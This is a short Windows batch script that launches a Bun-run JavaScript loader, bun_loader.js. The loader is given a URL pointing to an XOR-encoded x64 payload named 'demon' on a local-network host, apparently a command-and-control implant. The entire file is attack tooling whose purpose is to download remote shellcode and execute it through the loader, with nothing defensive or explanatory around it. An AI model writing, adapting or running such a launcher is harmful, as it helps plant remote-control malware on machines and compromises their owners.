@echo off
cd /d C:\Users\windows
set "SC=%~1"
if "%SC%"=="" set "SC=http://192.168.100.1:8080/demon.x64.bin.xor"
if exist "C:\Program Files\Bun\bun.exe" (
  "C:\Program Files\Bun\bun.exe" run "C:\Users\windows\bun_loader.js" "%SC%" > "C:\Users\windows\bun.log" 2>&1
) else (
  "C:\Users\windows\bun.exe" run "C:\Users\windows\bun_loader.js" "%SC%" > "C:\Users\windows\bun.log" 2>&1
)
